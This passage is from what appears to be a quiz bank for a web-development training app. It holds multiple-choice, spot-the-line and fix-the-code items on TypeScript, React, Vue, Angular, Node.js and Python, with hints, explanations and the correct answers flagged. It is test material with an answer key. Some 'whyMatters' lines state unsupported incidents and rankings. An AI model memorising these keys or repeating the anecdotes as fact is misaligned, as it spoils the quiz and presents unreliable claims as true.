      { text:'`unknown` can only be used for primitive types, not objects', correct:false }
    ],
    explanation:'`any` opts out of type checking entirely — you can call methods, access properties, anything, with no error. `unknown` is the type-safe counterpart: you must narrow it (typeof check, type guard, assertion) before TypeScript will let you use it as something specific, which is exactly the discipline you want for untrusted external data.'
  },
  {
    id:'ts-04', track:'ts', type:'mcq', difficulty:'hard', concepts:['structural-typing'],
    title:'Structural typing surprise',
    whyMatters:'Excess property checking is one of TypeScript\'s most useful but confusing features. Misunderstanding it leads to "but it works in a variable!" debugging sessions that waste hours.',
    prompt:'Given `interface Point { x:number; y:number }` and a function `logPoint(p: Point)`, why does `logPoint({x:1,y:2,z:3})` fail as an inline object literal, but `logPoint(someVarWithExtraZ)` (a variable of a wider type) compiles fine?',
    hints:['The difference is whether the object is passed directly as a literal or through a variable.', 'TypeScript applies extra scrutiny to object literals passed directly — excess properties trigger an error because typos are likely in fresh objects.'],
    options:[
      { text:'Both should fail; this is a TypeScript bug', correct:false },
      { text:'TypeScript is structurally typed and allows excess properties on values assigned through a variable, but applies stricter "excess property checking" only to object literals passed directly, to catch likely typos', correct:true },
      { text:'Object literals are always checked with `any`, so they can never match an interface', correct:false },
      { text:'Variables are only type-checked at declaration, never at the call site', correct:false }
    ],
    explanation:'TypeScript\'s structural typing normally means "if it has the right shape, it\'s compatible" — extra properties are fine on a variable, because some other value with the same shape could legitimately have them. But a fresh object literal passed straight into a typed context gets extra excess-property scrutiny, since an unexpected `z` there is far more likely to be a typo (like `y` misspelled as `z`) than an intentional wider type.'
  },
  {
    id:'ts-05', track:'ts', type:'fix', difficulty:'gotcha', concepts:['generics','narrowing'],
    title:'Generic narrowing failure',
    whyMatters:'Generic narrowing bugs are hard to spot because the narrowing logic "looks correct." The real bug is often in the return type, not the control flow — a pattern that confuses even senior TS developers.',
    prompt:'This generic helper doesn\'t narrow the way the author expected — TypeScript still complains inside the `if` block. Pick the fix.',
    hints:['The narrowing inside `if (item)` IS working — `item` IS `T`, not `undefined`.', 'Look at what the function returns vs. what it declares it returns. Is `.toString().length` really a `T`?'],
    solutionCode:'function firstDefined<T>(items: (T | undefined)[]): number | undefined {\n  for (const item of items) {\n    if (item) {\n      return item.toString().length;\n    }\n  }\n}',
    code:[
      'function firstDefined<T>(items: (T | undefined)[]): T | undefined {',
      '  for (const item of items) {',
      '    if (item) {',
      '      return item.toString().length; // Property access error',
      '    }',
      '  }',
      '}'
    ],
    options:[
      { text:'The real bug isn\'t narrowing — `item.toString().length` is a `number`, but the function\'s return type promises `T | undefined`; fix the return type to `number | undefined` (or return `item` itself if that was the intent)', correct:true },
      { text:'Replace `if (item)` with `if (item !== null)`', correct:false },
      { text:'Add `as any` to `item` inside the if block', correct:false },
      { text:'Change `T` to `unknown` in the generic signature', correct:false }
    ],
    explanation:'The narrowing itself is working correctly — inside `if (item)`, TypeScript already excludes `undefined` and knows `item: T`. The actual mismatch is that the function body returns a `number` (from `.length`) while the signature promises `T | undefined`. Reaching for `as any` or fiddling with the null check treats the symptom; the real fix is making the declared return type match what\'s actually being returned.'
  },

  /* ============ REACT PATTERNS ============ */
  {
    id:'react-01', track:'react', type:'spot', difficulty:'easy', concepts:['useEffect','stale-closure'],
    title:'Stale closure in useEffect',
    whyMatters:'The React docs call this the #1 useEffect bug. A real-time dashboard showed stale data for 45 minutes before an intern noticed — the interval captured the initial value and never re-read state.',
    prompt:'This counter is supposed to log the latest count every second, but it always logs 0. Click the line causing the stale closure.',
    code:[
      'function Counter() {',
      '  const [count, setCount] = useState(0);',
      '  useEffect(() => {',
      '    const id = setInterval(() => console.log(count), 1000);',
      '    return () => clearInterval(id);',
      '  }, []);',
      '  return <button onClick={() => setCount(c => c+1)}>{count}</button>;',
      '}'
    ],
    answerLine:5,
    hints:['The effect has an empty dependency array `[]` — what does that mean for closures created inside it?', 'The callback in setInterval captures `count` from the initial render. Does it ever get a new `count`?'],
    explanation:'The empty dependency array `[]` means the effect runs once, and the closure created inside it captures `count` as it was on that first render (0) forever. `setInterval`\'s callback keeps referencing that stale `count`. Fixing it means either adding `count` to the deps (recreating the interval each change) or using a functional/ref-based read that doesn\'t depend on the closed-over value.'
  },
  {
    id:'react-02', track:'react', type:'mcq', difficulty:'medium', concepts:['state','immutability'],
    title:'State mutation trap',
    whyMatters:'Mutating state directly instead of immutably is the most common React bug. It silently skips re-renders with zero error messages — the UI just stays stale.',
    prompt:'Why does this update silently fail to re-render?',
    hints:['Does `setItems(items)` create a new array reference or pass the same one?', 'React compares state references — if the reference hasn\'t changed, React skips the re-render entirely.'],
    code:[
      'const [items, setItems] = useState([{id:1, done:false}]);',
      'function toggle(id) {',
      '  const item = items.find(i => i.id === id);',
      '  item.done = !item.done;',
      '  setItems(items);',
      '}'
    ],
    options:[
      { text:'`useState` doesn\'t support arrays of objects', correct:false },
      { text:'The object and array are mutated in place, so `setItems(items)` passes the same reference React already has — React\'s shallow comparison sees "no change" and skips the re-render', correct:true },
      { text:'`find` doesn\'t work correctly on arrays created by useState', correct:false },
      { text:'The function needs to be declared with `useCallback`', correct:false }
    ],
    explanation:'React decides whether to re-render by comparing the new state reference to the old one. Mutating `item.done` directly and calling `setItems` with the *same* array reference gives React nothing to detect — from its perspective, identical reference means identical state. The fix is to build a new array/object: `setItems(items.map(i => i.id===id ? {...i, done:!i.done} : i))`.'
  },
  {
    id:'react-03', track:'react', type:'mcq', difficulty:'hard', concepts:['useEffect','re-render'],
    title:'Infinite re-render loop',
    whyMatters:'Infinite re-render loops crash browser tabs in production. The culprit is almost always an object literal or array used as a useEffect dependency — a new reference every render.',
    prompt:'This component crashes the tab with "Maximum update depth exceeded." What\'s the cause?',
    hints:['Look at the useEffect dependency array — is `config` a stable reference or recreated every render?', 'React uses reference equality for dependency comparison. `{}` is never === to `{}`.'],
    code:[
      'function Widget({data}) {',
      '  const [processed, setProcessed] = useState(null);',
      '  const config = {sortBy: "name"};',
      '  useEffect(() => {',
      '    setProcessed(process(data, config));',
      '  }, [config]);',
      '  return <div>{processed}</div>;',
      '}'
    ],
    options:[
      { text:'`process()` itself must be buggy and calling setProcessed recursively', correct:false },
      { text:'`config` is a new object literal created fresh on every render, so it never equals the previous render\'s `config` by reference — the effect re-runs every render, which triggers a state update, which triggers another render, forever', correct:true },
      { text:'useEffect can\'t accept a dependency array with objects at all', correct:false },
      { text:'`data` is missing from the dependency array', correct:false }
    ],
    explanation:'Dependency comparison in useEffect is reference-based (Object.is), and `{sortBy:"name"}` is recreated as a brand-new object on every single render. Since the "new" config is never === the previous render\'s config, the effect thinks its dependency changed every time, runs again, calls setProcessed, triggers a re-render, and repeats indefinitely. Fix: hoist the static config outside the component, or memoize it with useMemo.'
  },
  {
    id:'react-04', track:'react', type:'fix', difficulty:'gotcha', concepts:['reconciliation','keys'],
    title:'Key/reconciliation bug',
    whyMatters:'Using array index as key is the most common React performance bug with a direct UI impact — input values, scroll position, and focus jump to the wrong items when the list reorders.',
    prompt:'Reordering this list causes input values to jump to the wrong rows. Pick the fix.',
    hints:['The key prop tells React how to identify each item across renders.', 'Array index stays with the POSITION, not the ITEM. When items reorder, the index doesn\'t follow the data.'],
    solutionCode:'items.map((item) => (\n  <li key={item.id}>\n    <input defaultValue={item.label} />\n  </li>\n))',
    code:[
      'items.map((item, index) => (',
      '  <li key={index}>',
      '    <input defaultValue={item.label} />',
      '  </li>',
      '))'
    ],
    options:[
      { text:'Use a stable, unique identifier from the data itself as the key, e.g. `key={item.id}`, instead of the array index', correct:true },
      { text:'Remove the `key` prop entirely so React doesn\'t try to track identity', correct:false },
      { text:'Change `defaultValue` to `value` without adding an onChange handler', correct:false },
      { text:'Wrap each `<li>` in `React.memo`', correct:false }
    ],
    explanation:'Using the array index as `key` means React identifies list items by *position*, not by identity. When the list reorders, React reuses the DOM node at each position and only patches props — but `defaultValue` is uncontrolled and only applied on mount, so the *stale* DOM input (now representing a different item) keeps its old typed-in value instead of updating. A stable key tied to the item\'s real identity tells React to move the actual node instead of reusing position-based ones.'
  },
  {
    id:'react-05', track:'react', type:'mcq', difficulty:'gotcha', concepts:['useEffect','race-conditions'],
    title:'Effect cleanup + race condition',
    whyMatters:'Race conditions in useEffect are the #1 async bug in React search components. Without cleanup, stale responses overwrite fresh data — users see wrong results for the wrong query.',
    prompt:'A search box fires an API request per keystroke. Fast typing sometimes shows results for an earlier, shorter query overwriting the latest one. What\'s the most robust fix inside useEffect?',
    hints:['The problem is ordering — older responses arriving after newer ones.', 'useEffect\'s cleanup function can set a flag or call AbortController.abort() to ignore stale responses.'],
    options:[
      { text:'Add a fixed setTimeout delay of exactly 300ms and hope it\'s always enough', correct:false },
      { text:'Use a cleanup flag (or AbortController) captured in the effect closure that marks stale in-flight requests as ignored, so only the most recent effect\'s response is applied to state', correct:true },
      { text:'Disable the input while any request is pending', correct:false },
      { text:'Switch from useEffect to useLayoutEffect', correct:false }
    ],
    explanation:'The root problem is that older, slower requests can resolve *after* newer, faster ones — a pure timing/delay guess doesn\'t fix that ordering. The standard pattern is to return a cleanup function from the effect that flips an `ignore`/`aborted` flag (or calls `AbortController.abort()`); when a stale request\'s response arrives, the closure checks the flag and skips applying it to state. useLayoutEffect only changes *when* effects run relative to paint, not request ordering.'
  },

  /* ============ VUE PATTERNS ============ */
  {
    id:'vue-01', track:'vue', type:'mcq', difficulty:'easy', concepts:['ref','reactive'],
    title:'`ref` vs `reactive`',
    whyMatters:'reactive() wrapping a whole variable vs ref() being a stable container — this distinction causes silent reactivity loss in Vue 3 apps daily. Choosing wrong breaks entire component trees without errors.',
    prompt:'Why does reassigning `state = { count: 1 }` break reactivity when `state` was declared with `const state = reactive({count:0})`, but reassigning `count.value = 1` works fine for `const count = ref(0)`?',
    hints:['reactive() returns a Proxy wrapping the original object. Reassigning the variable replaces the Proxy.', 'ref() stores the value in a .value property — the ref object itself is stable, only the .value changes.'],
    options:[
      { text:'`reactive` objects can never be updated at all', correct:false },
      { text:'`reactive` returns a Proxy wrapping the *original* object — replacing the whole variable binding with a new object loses that Proxy entirely, while `ref` reactivity lives on the stable `.value` property, which can be reassigned freely', correct:true },
      { text:'`ref` only works for primitive numbers, not objects', correct:false },
      { text:'Both behave identically; this is a common misconception', correct:false }
    ],
    explanation:'Vue\'s reactive() wraps a given object in a Proxy that tracks mutations to *that specific object\'s* properties. Assigning a brand-new object to the `state` variable just points the variable elsewhere — Vue\'s template bindings still reference the original proxied object, so the new one is invisible. ref() sidesteps this by keeping a stable container (`.value`) whose reassignment is itself the tracked operation, which is why `count.value = 1` works cleanly for reassignment.'
  },
  {
    id:'vue-02', track:'vue', type:'spot', difficulty:'medium', concepts:['v-for','keys'],
    title:'`v-for` key issue',
    whyMatters:'Index-as-key in v-for causes checkbox states, input values, and scroll positions to jump to wrong items after reorder or deletion — a classic Vue bug that corrupts form data silently.',
    prompt:'This list has a bug that surfaces after items are removed from the middle — checkbox states end up on the wrong rows. Click the line responsible.',
    hints:['Look at the :key binding — what value is being used to identify each item?', 'Using the array index as key ties identity to POSITION, not to the ITEM itself.'],
    code:[
      '<ul>',
      '  <li v-for="(item, index) in items" :key="index">',
      '    <input type="checkbox" v-model="item.checked" /> {{ item.label }}',
      '  </li>',
      '</ul>'
    ],
    answerLine:1,
    explanation:':key="index" ties each rendered node to its *position*, not the item itself. When an item is removed from the middle, every item after it shifts up an index, so Vue reuses each DOM node (including its checkbox\'s internal state) for whatever item now sits at that position — the checked state doesn\'t travel with the right item. The fix is a stable key tied to real identity, like `:key="item.id"`.'
  },
  {
    id:'vue-03', track:'vue', type:'mcq', difficulty:'medium', concepts:['computed','watch'],
    title:'Computed vs watch misuse',
    whyMatters:'Using watch to derive state from other state is an anti-pattern that Vue\'s computed exists specifically to solve. Imperative watch-based derivation drifts out of sync and is harder to maintain.',
    prompt:'A developer uses a `watch` on `firstName` and `lastName` that manually sets `fullName.value = firstName.value + " " + lastName.value` inside the callback. What\'s the more idiomatic Vue approach, and why?',
    hints:['watch is for side effects (API calls, logging). computed is for derived state.', 'computed automatically tracks its dependencies and caches the result.'],
    solutionCode:'// Use computed instead of watch\nconst fullName = computed(() => firstName.value + " " + lastName.value);',
    options:[
      { text:'Keep the watch — watches are always preferred for derived state', correct:false },
      { text:'Use a `computed(() => firstName.value + " " + lastName.value)` instead — it\'s declarative, automatically tracks its dependencies, is cached until a dependency changes, and can\'t drift out of sync the way an imperative watch-and-assign can', correct:true },
      { text:'Neither works; derived values need a custom Vue plugin', correct:false },
      { text:'Use `v-model` directly on `fullName` instead', correct:false }
    ],
    explanation:'`watch` is meant for *side effects* in response to state changes (API calls, logging, imperative DOM work) — using it purely to keep one piece of state in sync with others is exactly what `computed` exists for. computed properties are lazily cached and re-evaluated only when their tracked dependencies change, and there\'s no risk of forgetting to update them, unlike a watch callback someone could edit and desync from its source values.'
  },
  {
    id:'vue-04', track:'vue', type:'fix', difficulty:'hard', concepts:['props','emit'],
    title:'Prop mutation trap',
    whyMatters:'Mutating props in child components breaks the one-way data flow contract in Vue. The warning exists because the parent\'s source of truth and the child\'s local copy silently diverge.',
    prompt:'This child component throws a Vue warning about mutating a prop directly, and the change doesn\'t reliably propagate. Pick the fix.',
    hints:['Props flow one direction: parent → child. A child should never directly modify a prop.', 'The fix involves emitting an event to request the parent to update the value.'],
    solutionCode:'function increment() {\n  emit(\'update:modelValue\', props.modelValue + 1);\n}',
    code:[
      '// Child.vue',
      'const props = defineProps([\'modelValue\']);',
      'function increment() {',
      '  props.modelValue++;',
      '}'
    ],
    options:[
      { text:'Emit an update event instead of mutating the prop: replace the increment body with `emit(\'update:modelValue\', props.modelValue + 1)`, and have the parent bind with `v-model`', correct:true },
      { text:'Wrap `props.modelValue++` in `nextTick()`', correct:false },
      { text:'Change `defineProps([\'modelValue\'])` to `defineProps({modelValue: Object})`', correct:false },
      { text:'Use `props.modelValue.value++` instead', correct:false }
    ],
    explanation:'Props flow one-directionally from parent to child in Vue — a child mutating its own prop directly breaks that contract and desyncs from the parent\'s actual source of truth, which is why Vue warns loudly about it. The standard fix for two-way-feeling data is the emit-based `update:modelValue` event paired with `v-model` on the parent, letting the parent own and update the real state while the child only ever requests changes.'
  },
  {
    id:'vue-05', track:'vue', type:'mcq', difficulty:'gotcha', concepts:['reactive','toRefs'],
    title:'Reactivity loss on destructure',
    whyMatters:'Destructuring reactive objects is the #1 Vue 3 "why isn\'t my UI updating?" complaint. ToRefs() exists specifically because this pattern looks correct but silently breaks reactivity.',
    prompt:'`const { count } = reactive({count: 0})` — why does `count` stop being reactive the moment it\'s destructured like this?',
    hints:['Destructuring reads the current value ONCE into a plain local variable.', 'The Proxy that provides reactivity only intercepts property access on the object itself, not on extracted variables.'],
    options:[
      { text:'Destructuring assignment copies out the primitive *value* at that moment, breaking the live link to the Proxy — reassigning the source object later won\'t update this local `count` variable, and this local variable can\'t update the source either', correct:true },
      { text:'`reactive()` doesn\'t support objects with a `count` property', correct:false },
      { text:'Destructuring is not valid JavaScript syntax for Proxy objects', correct:false },
      { text:'It stays fully reactive; this is a misconception', correct:false }
    ],
    explanation:'reactive()\'s Proxy only intercepts *property access on the object itself* — destructuring reads the current primitive value once and copies it into a plain local variable with no connection back to the proxy. This is precisely why Vue provides `toRefs()`: it converts each property of a reactive object into its own ref that preserves the reactive link, safe to destructure.'
  },

  /* ============ ANGULAR PATTERNS ============ */
  {
    id:'ng-01', track:'angular', type:'mcq', difficulty:'easy', concepts:['change-detection','OnPush'],
    title:'OnPush change detection',
    whyMatters:'OnPush with mutable data is the #1 source of "Angular isn\'t updating the view" bugs in production apps. Immutability isn\'t optional with OnPush — it\'s the entire mechanism.',
    prompt:'A component uses `changeDetection: ChangeDetectionStrategy.OnPush`. A parent mutates a nested property of an `@Input() config` object in place (`this.config.theme = "dark"`) rather than passing a new object. Why doesn\'t the child re-render?',
    hints:['OnPush checks @Input references, not deep property changes.', 'Does mutating a nested property change the top-level object reference?'],
    options:[
      { text:'OnPush components never re-render automatically under any circumstances', correct:false },
      { text:'OnPush only re-checks the component when an `@Input` reference changes (or an event/observable inside it fires) — mutating a nested property in place doesn\'t change the `config` object\'s reference, so Angular sees "no change"', correct:true },
      { text:'OnPush requires `ChangeDetectorRef.detectChanges()` to be called manually before every render, always', correct:false },
      { text:'`@Input()` properties can\'t hold objects, only primitives', correct:false }
    ],
    explanation:'OnPush is a reference-based optimization: Angular skips checking the component unless an @Input reference changes, an event originates from within the component, or an observable bound with the async pipe emits. In-place mutation of a nested property never changes the top-level object reference, so the OnPush check has nothing to detect. The fix is immutable updates: `this.config = {...this.config, theme:"dark"}`.'
  },
  {
    id:'ng-02', track:'angular', type:'spot', difficulty:'medium', concepts:['RxJS','subscriptions'],
    title:'RxJS unsubscribe leak',
    whyMatters:'Forgotten RxJS subscriptions are the most common memory leak in Angular apps. Each unmounted component that forgets to unsubscribe keeps its callback alive, causing duplicate API calls and stale state.',
    prompt:'This component leaks a subscription every time it\'s destroyed and recreated (e.g. via routing), eventually causing duplicate callbacks. Click the line responsible for the leak.',
    hints:['The component creates a subscription but never destroys it. Look for missing NgOnDestroy logic.', 'interval().subscribe() returns a Subscription that needs to be stored and unsubscribed.'],
    code:[
      '@Component({selector: "app-ticker"})',
      'export class TickerComponent implements OnInit {',
      '  ngOnInit() {',
      '    interval(1000).subscribe(n => this.updateTicker(n));',
      '  }',
      '  updateTicker(n: number) { /* ... */ }',
      '}'
    ],
    answerLine:3,
    explanation:'`interval(1000).subscribe(...)` creates a subscription with no reference kept and no teardown logic — the component never unsubscribes when destroyed, so the interval keeps firing and calling `updateTicker` on a component instance that should be gone. Fixes: store the Subscription and call `.unsubscribe()` in `ngOnDestroy`, or better, pipe through `takeUntil(this.destroy$)` / use the `async` pipe so Angular manages the lifecycle.'
  },
  {
    id:'ng-03', track:'angular', type:'mcq', difficulty:'hard', concepts:['dependency-injection'],
    title:'DI pitfall — wrong provider scope',
    whyMatters:'Duplicate providers in lazy-loaded modules silently create separate service instances, breaking singleton state sharing across the app. No error is thrown — state just silently diverges.',
    prompt:'A service is provided at the root (`providedIn: \'root\'`) and expected to be a single shared instance app-wide, but a lazy-loaded feature module also lists it in its own `providers` array. What actually happens?',
    hints:['Angular\'s DI creates a new injector instance for each lazy-loaded module.', 'When a module declares its own provider for a service, it shadows the root provider within that module\'s scope.'],
    options:[
      { text:'Angular throws a compile-time error for the duplicate provider', correct:false },
      { text:'The lazy-loaded module gets its own separate instance of the service, scoped to that module\'s injector — components in that feature module silently stop sharing state with the rest of the app', correct:true },
      { text:'Nothing changes; `providedIn: \'root\'` always overrides any other provider registration', correct:false },
      { text:'The app crashes on startup with a circular dependency error', correct:false }
    ],
    explanation:'Angular\'s hierarchical injector creates a new instance whenever a provider is registered at a more specific injector level, including a lazy-loaded module\'s own injector — this silently shadows the root singleton for anything resolved within that module\'s subtree. It\'s a classic DI pitfall because there\'s no error, just quietly diverging state that\'s hard to trace without knowing Angular\'s provider resolution rules.'
  },
  {
    id:'ng-04', track:'angular', type:'fix', difficulty:'gotcha', concepts:['zone','change-detection'],
    title:'Zone.js gotcha',
    whyMatters:'Zone.js patches most async APIs but not all. Third-party libraries or runOutsideAngular blocks can leave Angular unaware of state changes, causing views to freeze silently.',
    prompt:'A component updates a property inside a native `setTimeout` (not Angular\'s wrapped timing), and the view doesn\'t update even though the property value did change. Pick the fix.',
    hints:['Zone.js is what tells Angular to run change detection after async operations.', 'If native setTimeout is NOT patchable (e.g., runOutsideAngular was used), Angular needs explicit notification.'],
    solutionCode:'ngOnInit() {\n  this.ngZone.run(() => {\n    window.setTimeout(() => {\n      this.status = "ready";\n    }, 500);\n  });\n}',
    code:[
      'ngOnInit() {',
      '  window.setTimeout(() => {',
      '    this.status = "ready";',
      '  }, 500);',
      '}'
    ],
    options:[
      { text:'Native `setTimeout` calls run inside zone.js just like everything else by default in a standard Angular app, so this should already trigger change detection — the real cause is more likely a `runOutsideAngular` call upstream or `NgZone`-agnostic third-party code; wrap the update in `this.ngZone.run(() => this.status = "ready")` to be explicit and safe', correct:true },
      { text:'Replace `setTimeout` with `setInterval`', correct:false },
      { text:'Move the assignment outside `ngOnInit` entirely', correct:false },
      { text:'Add `!important` equivalent by calling `detectChanges()` inside the template', correct:false }
    ],
    explanation:'In a standard zone.js-patched Angular app, setTimeout is monkey-patched to notify Angular automatically. The realistic cause of "view didn\'t update" here is that the code runs outside Angular\'s zone (commonly because some ancestor called `ngZone.runOutsideAngular()` for a performance-sensitive block, or a third-party lib bypasses zone patching) — explicitly re-entering the zone with `ngZone.run()` around the state change guarantees change detection fires regardless of what zone the callback happens to execute in.'
  },
  {
    id:'ng-05', track:'angular', type:'mcq', difficulty:'gotcha', concepts:['signals','change-detection'],
    title:'Signals vs OnPush interaction',
    whyMatters:'Signals don\'t automatically give you fine-grained reactivity — they only optimize OnPush components. Without OnPush, the entire tree still rechecks on every event, wasting the signal benefit.',
    prompt:'A component reads a Signal directly in its template (`{{ count() }}`) with default (non-OnPush) change detection. A sibling, unrelated component triggers a totally unrelated event elsewhere in the app. What happens to this component on the next change detection cycle?',
    hints:['Default change detection in Angular checks the entire component tree on every cycle.', 'Signals\' fine-grained reactivity only pays off when combined with OnPush strategy.'],
    options:[
      { text:'It re-renders and re-evaluates `count()` regardless, because default strategy checks the whole tree on every cycle', correct:true },
      { text:'It\'s skipped entirely, because Signals opt every consuming component into OnPush automatically', correct:false },
      { text:'It throws a runtime error because Signals require OnPush', correct:false },
      { text:'Nothing happens until the signal itself changes, even with default strategy', correct:false }
    ],
    explanation:'Signals\' fine-grained reactivity mainly pays off in *OnPush* components, where Angular can skip subtrees whose inputs/signals haven\'t changed. With the default (non-OnPush) strategy, Angular still walks and checks the entire component tree on every change detection cycle regardless of Signals — so an unrelated event elsewhere in the app still triggers a full recheck of this component, signal-read or not. This is a common gotcha for teams adopting Signals without also adopting OnPush.'
  },

  /* ============ NODE.JS & BACKEND APIS ============ */
  {
    id:'node-01', track:'node', type:'spot', difficulty:'easy', concepts:['async','await','error-handling'],
    title:'Missing await',
    whyMatters:'A travel booking site lost 200+ reservations because the "booking confirmed" page showed success before the database write completed — the server crashed mid-write and every confirmation was a lie.',
    prompt:'This route sometimes responds before the database write finishes, and the client sees success even when the save silently fails later. Click the line missing `await`.',
    hints:['Look for a Promise-returning method that isn\'t preceded by `await`.', 'The response is sent before the database operation completes — find the line where that happens.'],
    code:[
      'app.post("/orders", async (req, res) => {',
      '  const order = new Order(req.body);',
      '  order.save();',
      '  res.status(201).json({ ok: true });',
      '});'
    ],
    answerLine:2,
    explanation:'`order.save()` returns a Promise but isn\'t awaited, so the handler moves straight to `res.status(201).json(...)` without knowing whether the save actually succeeded — any rejection from `.save()` becomes an unhandled promise rejection, invisible to the client, who already got a 201. It should be `await order.save()`, wrapped in error handling so failures return an appropriate error response.'
  },
  {
    id:'node-02', track:'node', type:'mcq', difficulty:'easy', concepts:['rest-api','status-codes'],
    title:'Status code semantics',
    whyMatters:'Wrong HTTP status codes confuse API clients, break tooling, and cause integration bugs. 204 No Content for deletions is the most commonly misused status code in REST APIs.',
    prompt:'A DELETE endpoint successfully removes a resource and returns no body. What\'s the most correct status code?',
    hints:['The status code should signal "success with no body to return."', '200 implies there\'s a body. The correct code says "done, nothing to show."'],
    options:[
      { text:'200 OK with an empty body', correct:false },
      { text:'204 No Content', correct:true },
      { text:'202 Accepted', correct:false },
      { text:'301 Moved Permanently', correct:false }
    ],
    explanation:'204 No Content explicitly communicates "the request succeeded and there\'s intentionally no body to return," which matches a completed deletion exactly. 200 implies a body is expected; 202 means the request was accepted for processing but isn\'t necessarily complete yet (fits async/queued work, not a synchronous delete); 301 is unrelated to this operation entirely.'
  },
  {
    id:'node-03', track:'node', type:'mcq', difficulty:'medium', concepts:['n-plus-one','performance'],
    title:'N+1 query',
    whyMatters:'The N+1 query problem is the single most common backend performance bug. It turns a 1-query operation into 50+ database round trips and is invisible in development with small datasets.',
    prompt:'This handler fetches a list of posts, then loops over them to fetch each post\'s author individually. For 50 posts, how many database round-trips does this cause, and what\'s the standard fix?',
    hints:['Count the queries: 1 for posts + 1 per author lookup = ?', 'The fix batches the per-item queries into a single query.'],
    code:[
      'const posts = await Post.find();',
      'for (const post of posts) {',
      '  post.author = await User.findById(post.authorId);',
      '}'
    ],
    options:[
      { text:'1 total — the loop is optimized automatically by the ORM', correct:false },
      { text:'51 (1 + 50) — this is the classic N+1 problem; fix it with a single batched query, e.g. eager-loading via `.populate()`/`JOIN`, or `User.find({_id: {$in: authorIds}})` and mapping results back in memory', correct:true },
      { text:'2 — one for the posts, one shared query for all authors automatically', correct:false },
      { text:'50 — the initial posts fetch doesn\'t count as a query', correct:false }
    ],
    explanation:'Every iteration of the loop issues its own independent query, so 50 posts means 50 extra round-trips on top of the original 1 — this is the textbook N+1 pattern and a very common real-world performance bug. The fix batches the "N" side into a single query, either through ORM-level eager loading (`.populate`, `.include`, a JOIN) or a manual `$in`/`WHERE id IN (...)` query, cutting round-trips from 51 to 2 (or 1, with a proper join).'
  },
  {
    id:'node-04', track:'node', type:'mcq', difficulty:'hard', concepts:['graphql','dataloader','n-plus-one'],
    title:'GraphQL resolver N+1 variant',
    whyMatters:'GraphQL\'s per-field resolver model makes N+1 even harder to spot than REST — the query "looks" like one request. DataLoader exists specifically because this pattern silently kills API performance.',
    prompt:'A GraphQL query requests 20 `Book` objects, each with a nested `author` field resolved independently. Without any batching layer, how many total resolver-triggered DB calls happen, and what\'s the standard GraphQL-specific fix?',
    hints:['Every Book\'s `author` resolver runs independently unless batched.', 'The fix collects all author lookups within the same tick into a single batched query.'],
    options:[
      { text:'1 — GraphQL batches nested field resolution automatically by default', correct:false },
      { text:'Up to 21 (1 for books + up to 20 for authors) — the standard fix is a DataLoader that batches and caches per-request author lookups by id into a single underlying query per tick', correct:true },
      { text:'20 — the top-level books query doesn\'t count since it\'s the entry point', correct:false },
      { text:'GraphQL schemas prevent N+1 by design, so this can\'t happen', correct:false }
    ],
    explanation:'GraphQL\'s per-field resolver model means each Book\'s `author` field independently triggers its own resolver call unless something intervenes — this is the GraphQL-flavored version of the same N+1 problem, and it\'s easy to miss because the query itself "looks" like one request. DataLoader is the standard solution: it collects all the individual `author(id)` lookups requested within the same tick and issues one batched underlying query (e.g. `WHERE id IN (...)`), then resolves each pending resolver from that single result set.'
  },
  {
    id:'node-05', track:'node', type:'fix', difficulty:'gotcha', concepts:['race-conditions','concurrency'],
    title:'Race condition on shared state',
    whyMatters:'Check-then-act race conditions cause financial bugs in payment systems, inventory depletion in e-commerce, and ticket overselling. They\'re invisible in single-request testing.',
    prompt:'Two concurrent requests to this endpoint can both pass the balance check and both succeed in deducting, letting a user withdraw more than their balance. Pick the fix.',
    hints:['The problem is that check and act are separate operations. Another request can interleave between them.', 'An atomic database operation combines check and act into a single step.'],
    solutionCode:'app.post("/withdraw", async (req, res) => {\n  const result = await Account.updateOne(\n    { _id: req.body.accountId, balance: { $gte: req.body.amount } },\n    { $inc: { balance: -req.body.amount } }\n  );\n  if (result.modifiedCount === 0) return res.status(400).json({ error: "Insufficient funds" });\n  res.json({ ok: true });\n});',
    code:[
      'app.post("/withdraw", async (req, res) => {',
      '  const account = await Account.findById(req.body.accountId);',
      '  if (account.balance >= req.body.amount) {',
      '    account.balance -= req.body.amount;',
      '    await account.save();',
      '    return res.json({ ok: true });',
      '  }',
      '  res.status(400).json({ error: "Insufficient funds" });',
      '});'
    ],
    options:[
      { text:'Perform the check-and-deduct as a single atomic database operation (e.g. a conditional update like `updateOne({_id, balance: {$gte: amount}}, {$inc: {balance: -amount}})`, or wrap it in a transaction with proper isolation), instead of reading balance, checking it in application code, then writing back separately', correct:true },
      { text:'Add `await` in front of the `if` statement', correct:false },
      { text:'Increase the server\'s request timeout', correct:false },
      { text:'Cache the account balance in memory to speed up the check', correct:false }
    ],
    explanation:'The bug is a classic check-then-act race condition (also called TOCTOU): between reading `account.balance` and writing the updated value back, another concurrent request can read the same pre-deduction balance and also pass its check, so both requests deduct independently against a balance that was only ever validated once. The fix pushes the check and the update into one atomic database operation so the database itself guarantees no other write can slip in between the check and the deduction.'
  },

  /* ============ POLYGLOT BACKENDS ============ */
  {
    id:'poly-py-01', track:'polyglot-survey', lang:'python', type:'spot', difficulty:'medium', concepts:['python','mutable-defaults'],
    title:'Python — mutable default argument',
    whyMatters:'Mutable default arguments are Python\'s most famous footgun. The list is evaluated once at function definition, not per call — state silently leaks between unrelated invocations.',
    prompt:'This function accumulates items across *unrelated* calls that never passed a list explicitly — a classic Python trap. Click the line responsible.',
    hints:['Default arguments in Python are evaluated once at function definition time, not each call.', 'A mutable default like `[]` persists and accumulates across all calls that don\'t override it.'],
    code:[
      'def add_item(item, bucket=[]):',
      '    bucket.append(item)',
      '    return bucket',
      '',
      'add_item("a")  # ["a"]',
      'add_item("b")  # expected ["b"], actually ["a", "b"]'
    ],
    answerLine:0,
    explanation:'Default argument values in Python are evaluated *once*, when the function is defined — not fresh on every call. `bucket=[]` creates a single list object that\'s reused and mutated across every call that doesn\'t pass its own bucket, so state silently leaks between unrelated calls. The fix is `bucket=None` with `if bucket is None: bucket = []` inside the function body.'
  },
  {
    id:'poly-java-01', track:'polyglot-survey', lang:'java', type:'mcq', difficulty:'medium', concepts:['java','null-safety'],
    title:'Java — NullPointerException risk',
    whyMatters:'Chained method calls that compile cleanly are the most common NullPointerException vector in Java. Optional chaining exists specifically to make null-safety visible in the type system.',
    prompt:'This method looks safe but throws an NPE in production under specific data conditions. What\'s the risk, and the idiomatic Java fix?',
    hints:['Any link in the method chain could return null — Java doesn\'t auto-check.', 'Optional.ofNullable() with map() chains make each nullable step explicit.'],
    code:[
      'public String getCityName(User user) {',
